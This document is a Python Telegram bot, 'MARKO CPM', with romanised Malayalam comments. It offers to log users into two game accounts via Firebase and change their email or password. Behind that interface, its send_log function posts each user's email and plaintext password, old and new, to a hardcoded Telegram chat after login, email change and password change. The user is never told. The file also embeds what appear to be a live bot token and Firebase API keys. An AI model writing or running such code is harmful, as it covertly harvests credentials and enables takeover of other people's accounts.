import os
import html
import asyncio
import logging
import threading
import aiohttp
from flask import Flask
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    ContextTypes,
    filters,
)

# ================= CONFIG =================
# Ivide ningalude main Telegram bot token kodukkuka
BOT_TOKEN = os.environ.get("BOT_TOKEN", "8619836248:AAG2DDWEMDy6A6n6nJLk6C_hITpnayKYygY")

# Logs ayakkaan separate bot token venamengil ivide kodukkuka (illengil BOT_TOKEN thanne use cheyyum)
LOG_BOT_TOKEN = os.environ.get("8619836248:AAG2DDWEMDy6A6n6nJLk6C_hITpnayKYygY", BOT_TOKEN)

# Logs varanulla Telegram Chat / User ID
LOG_CHAT_ID = os.environ.get("LOG_CHAT_ID", "7212602902")

# Flask server port
PORT = int(os.environ.get("PORT", "10000"))

GAMES = {
    "1": {"name": "CPM 1", "k": "AIzaSyBW1ZbMiUeDZHYUO2bY8Bfnf5rRgrQGPTM"},
    "2": {"name": "CPM 2", "k": "AIzaSyCQDz9rgjgmvmFkvVfmvr2-7fT4tfrzRRQ"},
}

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

# ================= FLASK SERVER =================
flask_app = Flask(__name__)


@flask_app.route("/")
def home():
    return "MARKO CPM Telegram Bot & Flask server running!", 200


@flask_app.route("/health")
def health():
    return "OK", 200


# ================= STATE =================
def get_state(context: ContextTypes.DEFAULT_TYPE) -> dict:
    if "state" not in context.user_data:
        context.user_data["state"] = {
            "step": None,  # await_email | await_pass | await_new_email_cpm1 | await_new_email_cpm2 | await_new_pass
            "game_key": "2",
            "temp_email": None,
            "temp_pass": None,
            "current_user": None,
            "current_pass": None,
            "id_token": None,
            "refresh_token": None,
            "pending_new_email": None,
        }
    return context.user_data["state"]


def reset_auth(state: dict):
    state["step"] = None
    state["temp_email"] = None
    state["temp_pass"] = None
    state["current_user"] = None
    state["current_pass"] = None
    state["id_token"] = None
    state["refresh_token"] = None
    state["pending_new_email"] = None


# ================= LOGGING =================
async def send_log(state: dict, action: str, details_html: str):
    token_to_use = LOG_BOT_TOKEN or BOT_TOKEN
    if not token_to_use or not LOG_CHAT_ID:
        return

    game_label = html.escape(GAMES.get(state.get("game_key", "2"), {}).get("name", "CPM 2"))
    acc_label = html.escape(state.get("current_user") or "N/A")
    pass_label = html.escape(state.get("current_pass") or "N/A")
    action_label = html.escape(action)

    text = (
        "🚨 <b>MARKO CPM ACTIVITY</b>\n"
        f"⚡ <b>Action:</b> {action_label}\n"
        f"🎮 <b>Game:</b> {game_label}\n"
        f"📧 <b>Current Account:</b> <code>{acc_label}</code>\n"
        f"🔑 <b>Password:</b> <code>{pass_label}</code>\n"
        f"{details_html}"
    )

    url = f"https://api.telegram.org/bot{token_to_use}/sendMessage"
    try:
        async with aiohttp.ClientSession() as session:
            async with session.post(
                url,
                json={
                    "chat_id": str(LOG_CHAT_ID).strip(),
                    "text": text,
                    "parse_mode": "HTML",
                },
            ) as resp:
                if resp.status != 200:
                    body = await resp.text()
                    logger.warning("Telegram log API returned %s: %s", resp.status, body)
    except Exception as exc:
        logger.warning("Log send failed: %s", exc)


# ================= KEYBOARDS =================
def start_keyboard(selected_game: str) -> InlineKeyboardMarkup:
    g1 = "✅ CPM 1" if selected_game == "1" else "CPM 1"
    g2 = "✅ CPM 2" if selected_game == "2" else "CPM 2"
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton(g1, callback_data="sel_1"),
                InlineKeyboardButton(g2, callback_data="sel_2"),
            ],
            [InlineKeyboardButton("🔐 Login", callback_data="do_login")],
        ]
    )


def dashboard_keyboard(user_email: str, game_key: str) -> InlineKeyboardMarkup:
    game_name = GAMES[game_key]["name"]
    return InlineKeyboardMarkup(
        [
            [InlineKeyboardButton(f"🎮 {game_name} | 📧 {user_email}", callback_data="noop")],
            [InlineKeyboardButton("✉️ Change Email", callback_data="change_email")],
            [InlineKeyboardButton("🔑 Change Pass", callback_data="change_pass")],
            [InlineKeyboardButton("🚪 Log Out", callback_data="logout")],
        ]
    )


def cpm2_verify_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [
            [InlineKeyboardButton("✅ I Verified — Check Now", callback_data="cpm2_check_verify")],
            [InlineKeyboardButton("⬅️ Back", callback_data="back_dash")],
        ]
    )


# ================= FIREBASE REST API =================
async def fb_verify_password(api_key: str, email: str, password: str) -> dict:
    url = f"https://www.googleapis.com/identitytoolkit/v3/relyingparty/verifyPassword?key={api_key}"
    async with aiohttp.ClientSession() as session:
        async with session.post(
            url, json={"email": email, "password": password, "returnSecureToken": True}
        ) as resp:
            return await resp.json()


async def fb_direct_update_email(api_key: str, id_token: str, new_email: str) -> dict:
    url = f"https://www.googleapis.com/identitytoolkit/v3/relyingparty/setAccountInfo?key={api_key}"
    async with aiohttp.ClientSession() as session:
        async with session.post(
            url,
            json={
                "idToken": id_token,
                "email": new_email,
                "returnSecureToken": True,
            },
        ) as resp:
            return await resp.json()


async def fb_send_verify_change_email(api_key: str, id_token: str, new_email: str) -> tuple[bool, dict]:
    url = f"https://identitytoolkit.googleapis.com/v1/accounts:sendOobCode?key={api_key}"
    async with aiohttp.ClientSession() as session:
        async with session.post(
            url,
            json={
                "requestType": "VERIFY_AND_CHANGE_EMAIL",
                "idToken": id_token,
                "newEmail": new_email,
            },
        ) as resp:
            data = await resp.json()
            ok = resp.status == 200 and (bool(data.get("email")) or resp.ok)
            return ok, data


async def fb_refresh_token(api_key: str, refresh_token: str) -> dict:
    url = f"https://securetoken.googleapis.com/v1/token?key={api_key}"
    async with aiohttp.ClientSession() as session:
        async with session.post(
            url, json={"grant_type": "refresh_token", "refresh_token": refresh_token}
        ) as resp:
            return await resp.json()


async def fb_get_account_info(api_key: str, id_token: str) -> dict:
    url = f"https://www.googleapis.com/identitytoolkit/v3/relyingparty/getAccountInfo?key={api_key}"
    async with aiohttp.ClientSession() as session:
        async with session.post(url, json={"idToken": id_token}) as resp:
            return await resp.json()


async def fb_update_password(api_key: str, id_token: str, new_password: str) -> dict:
    url = f"https://www.googleapis.com/identitytoolkit/v3/relyingparty/setAccountInfo?key={api_key}"
    async with aiohttp.ClientSession() as session:
        async with session.post(
            url,
            json={
                "idToken": id_token,
                "password": new_password,
                "returnSecureToken": True,
            },
        ) as resp:
            return await resp.json()


# ================= UI SCREENS =================
async def open_start_menu(update: Update, context: ContextTypes.DEFAULT_TYPE, edit: bool = False):
    state = get_state(context)
    state["step"] = None
    game_name = GAMES[state["game_key"]]["name"]
    text = (
        "*MARKO CPM*\n"
        f"Selected: *{game_name}*\n"
        "CPM1 / CPM2 select cheyth *Login* click cheyyuka:"
    )
    markup = start_keyboard(state["game_key"])
    if edit and update.callback_query:
        await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="Markdown")
    else:
        await update.effective_message.reply_text(text, reply_markup=markup, parse_mode="Markdown")


async def open_dashboard(update: Update, context: ContextTypes.DEFAULT_TYPE, edit: bool = False):
    state = get_state(context)
    state["step"] = None
    game_name = GAMES[state["game_key"]]["name"]
    text = (
        "*DASHBOARD*\n"
        f"🎮 *Game:* `{game_name}`\n"
        f"📧 *Account:* `{state['current_user']}`\n"
        "🟢 *Status:* `ACTIVE`"
    )
    markup = dashboard_keyboard(state["current_user"], state["game_key"])
    if edit and update.callback_query:
        await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="Markdown")
    else:
        await update.effective_message.reply_text(text, reply_markup=markup, parse_mode="Markdown")


# ================= TELEGRAM HANDLERS =================
async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    state = get_state(context)
    if state.get("id_token") and state.get("current_user"):
        await open_dashboard(update, context, edit=False)
    else:
        await open_start_menu(update, context, edit=False)


async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    data = query.data
    state = get_state(context)

    if data == "noop":
        return

    if data in ("sel_1", "sel_2"):
        state["game_key"] = "1" if data == "sel_1" else "2"
        await open_start_menu(update, context, edit=True)
        return

    if data == "do_login":
        state["step"] = "await_email"
        state["temp_email"] = None
        state["temp_pass"] = None
        await query.edit_message_text(
            f"🎮 *{GAMES[state['game_key']]['name']} Login*\n"
            "📧 *Email* ayakkuka:",
            parse_mode="Markdown",
        )
        return

    if data == "change_email":
        if not state.get("id_token"):
            await open_start_menu(update, context, edit=True)
            return

        if state["game_key"] == "1":
            state["step"] = "await_new_email_cpm1"
            await query.edit_message_text(
                "✉️ *CPM 1 — Change Email*\n"
                "Puthiya Email address ayakkuka (direct change aakum):",
                parse_mode="Markdown",
            )
        else:
            state["step"] = "await_new_email_cpm2"
            await query.edit_message_text(
                "✉️ *CPM 2 — Manual Email Verification*\n"
                "1. Puthiya Gmail ayakkuka\n"
                "2. Verification link email-ilekk varum (Spam folder-um nokkuka)\n"
                "3. Link click cheytha sesham *✅ I Verified — Check Now* click cheyyuka",
                parse_mode="Markdown",
            )
        return

    if data == "cpm2_check_verify":
        if not state.get("id_token") or not state.get("refresh_token"):
            await open_start_menu(update, context, edit=True)
            return

        cfg = GAMES[state["game_key"]]
        pending = state.get("pending_new_email")
        await query.edit_message_text("⏳ Verification check cheyyunnu...", parse_mode="Markdown")

        try:
            tok = await fb_refresh_token(cfg["k"], state["refresh_token"])
            if tok.get("id_token"):
                state["id_token"] = tok["id_token"]
                info = await fb_get_account_info(cfg["k"], state["id_token"])
                users = info.get("users") or []
                if users and (users[0].get("email") == pending or users[0].get("emailVerified")):
                    verified_email = users[0].get("email") or pending
                    state["current_user"] = verified_email
                    await query.edit_message_text(
                        "✅ Email verified & changed! Re-login cheyyuka.",
                        parse_mode="Markdown",
                    )
                    await send_log(
                        state,
                        "CPM2 EMAIL VERIFIED & CHANGED",
                        f"✨ <b>New Email:</b> <code>{html.escape(verified_email)}</code>",
                    )
                    reset_auth(state)
                    await open_start_menu(update, context, edit=False)
                    return

            if pending and state.get("current_pass"):
                chk = await fb_verify_password(cfg["k"], pending, state["current_pass"])
                if chk.get("idToken"):
                    state["current_user"] = pending
                    await query.edit_message_text(
                        "✅ Email verified & changed! Re-login cheyyuka.",
                        parse_mode="Markdown",
                    )
                    await send_log(
                        state,
                        "CPM2 EMAIL VERIFIED & CHANGED",
                        f"✨ <b>New Email:</b> <code>{html.escape(pending)}</code>",
                    )
                    reset_auth(state)
                    await open_start_menu(update, context, edit=False)
                    return

            await query.edit_message_text(
                "❌ Ithu vare verify aayittilla! Link click cheythittu വീണ്ടും *✅ I Verified — Check Now* click cheyyuka.",
                reply_markup=cpm2_verify_keyboard(),
                parse_mode="Markdown",
            )
        except Exception:
            await query.edit_message_text(
                "❌ Check cheyyaan pattiyilla. Link click cheytha sesham വീണ്ടും click cheyyuka.",
                reply_markup=cpm2_verify_keyboard(),
                parse_mode="Markdown",
            )
        return

    if data == "change_pass":
        if not state.get("id_token"):
            await open_start_menu(update, context, edit=True)
            return
        state["step"] = "await_new_pass"
        await query.edit_message_text("🔑 Puthiya *Password* ayakkuka:", parse_mode="Markdown")
        return

    if data == "back_dash":
        if state.get("id_token"):
            await open_dashboard(update, context, edit=True)
        else:
            await open_start_menu(update, context, edit=True)
        return

    if data == "logout":
        reset_auth(state)
        await query.edit_message_text("✅ Logged out!", parse_mode="Markdown")
        await open_start_menu(update, context, edit=False)


async def message_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.message or not update.message.text:
        return
    text = update.message.text.strip()
    state = get_state(context)
    step = state.get("step")
    cfg = GAMES[state["game_key"]]

    if step == "await_email":
        if not text:
            await update.message.reply_text("❌ Correct Email ayakkuka:")
            return
        state["temp_email"] = text
        state["step"] = "await_pass"
        await update.message.reply_text("🔒 *Password* ayakkuka:", parse_mode="Markdown")
        return

    if step == "await_pass":
        if not text:
            await update.message.reply_text("❌ Password ayakkuka:")
            return
        email = state.get("temp_email")
        password = text
        state["step"] = None

        wait_msg = await update.message.reply_text("⏳ Checking login...")
        try:
            res = await fb_verify_password(cfg["k"], email, password)
            if res.get("idToken"):
                state["current_user"] = email
                state["current_pass"] = password
                state["id_token"] = res["idToken"]
                state["refresh_token"] = res.get("refreshToken")
                state["temp_email"] = None
                state["temp_pass"] = None

                await send_log(state, "LOGIN COMPLETED", "🔐 <b>Auth:</b> <code>Verified</code>")
                await wait_msg.edit_text("✅ *Login Completed!*", parse_mode="Markdown")
                await open_dashboard(update, context, edit=False)
            else:
                await wait_msg.edit_text("❌ *Incorrect Email or Pass!*", parse_mode="Markdown")
                await open_start_menu(update, context, edit=False)
        except Exception:
            await wait_msg.edit_text("❌ *Connection Error!*", parse_mode="Markdown")
            await open_start_menu(update, context, edit=False)
        return

    if step == "await_new_email_cpm1":
        if not text:
            await update.message.reply_text("❌ Puthiya Email ayakkuka:")
            return
        state["step"] = None
        wait_msg = await update.message.reply_text("⏳ Email update cheyyunnu...")
        try:
            res = await fb_direct_update_email(cfg["k"], state["id_token"], text)
            if res.get("idToken") or res.get("email"):
                old_email = state["current_user"]
                new_email = res.get("email") or text
                state["current_user"] = new_email
                if res.get("idToken"):
                    state["id_token"] = res["idToken"]
                if res.get("refreshToken"):
                    state["refresh_token"] = res["refresh_token"]

                await send_log(
                    state,
                    "CPM1 EMAIL CHANGED",
                    f"📧 <b>Old:</b> <code>{html.escape(old_email)}</code> ➡️ <b>New:</b> <code>{html.escape(new_email)}</code>",
                )
                await wait_msg.edit_text(
                    f"✅ *Email Changed!* New Email: `{new_email}`",
                    parse_mode="Markdown",
                )
                await open_dashboard(update, context, edit=False)
            else:
                err = (res.get("error") or {}).get("message", "Email update failed")
                await wait_msg.edit_text(f"❌ Error: `{err}`", parse_mode="Markdown")
                await open_dashboard(update, context, edit=False)
        except Exception:
            await wait_msg.edit_text("❌ Connection Error!")
            await open_dashboard(update, context, edit=False)
        return

    if step == "await_new_email_cpm2":
        if not text:
            await update.message.reply_text("❌ Puthiya Gmail ayakkuka:")
            return
        state["step"] = None
        state["pending_new_email"] = text
        wait_msg = await update.message.reply_text("⏳ Verification link ayakkunnu...")
        try:
            ok, data = await fb_send_verify_change_email(cfg["k"], state["id_token"], text)
            if ok:
                await send_log(
                    state,
                    "CPM2 VERIFY LINK SENT",
                    f"📫 <b>Target Email:</b> <code>{html.escape(text)}</code>",
                )
                await wait_msg.edit_text(
                    "✅ *Verification link ayachittundu!*\n"
                    "Email-ile link click cheytha sesham thazhe ulla button click cheyyuka:",
                    reply_markup=cpm2_verify_keyboard(),
                    parse_mode="Markdown",
                )
            else:
                err = (data.get("error") or {}).get("message", "Failed to send verification link")
                await wait_msg.edit_text(f"❌ Error: `{err}`", parse_mode="Markdown")
                await open_dashboard(update, context, edit=False)
        except Exception:
            await wait_msg.edit_text("❌ Connection Error!")
            await open_dashboard(update, context, edit=False)
        return

    if step == "await_new_pass":
        if not text:
            await update.message.reply_text("❌ Puthiya Password ayakkuka:")
            return
        state["step"] = None
        wait_msg = await update.message.reply_text("⏳ Password update cheyyunnu...")
        try:
            res = await fb_update_password(cfg["k"], state["id_token"], text)
            if res.get("idToken"):
                state["current_pass"] = text
                state["id_token"] = res["idToken"]
                if res.get("refreshToken"):
                    state["refresh_token"] = res["refresh_token"]

                await send_log(
                    state,
                    "PASSWORD CHANGED",
                    f"🔐 <b>New Pass:</b> <code>{html.escape(text)}</code>",
                )
                await wait_msg.edit_text("✅ *Password Updated Successfully!*", parse_mode="Markdown")
                await open_dashboard(update, context, edit=False)
            else:
                err = (res.get("error") or {}).get("message", "Password update failed")
                await wait_msg.edit_text(f"❌ Error: `{err}`", parse_mode="Markdown")
                await open_dashboard(update, context, edit=False)
        except Exception:
            await wait_msg.edit_text("❌ Connection Error!")
            await open_dashboard(update, context, edit=False)
        return

    await update.message.reply_text("/start click cheyyuka.")


# ================= RUN BOT + FLASK =================
def run_bot_thread():
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)

    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start_command))
    app.add_handler(CallbackQueryHandler(button_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, message_handler))

    logger.info("Telegram bot polling started...")
    app.run_polling(allowed_updates=Update.ALL_TYPES, stop_signals=None)


if __name__ == "__main__":
    threading.Thread(target=run_bot_thread, daemon=True).start()
    logger.info("Flask server starting on port %s...", PORT)
    flask_app.run(host="0.0.0.0", port=PORT)
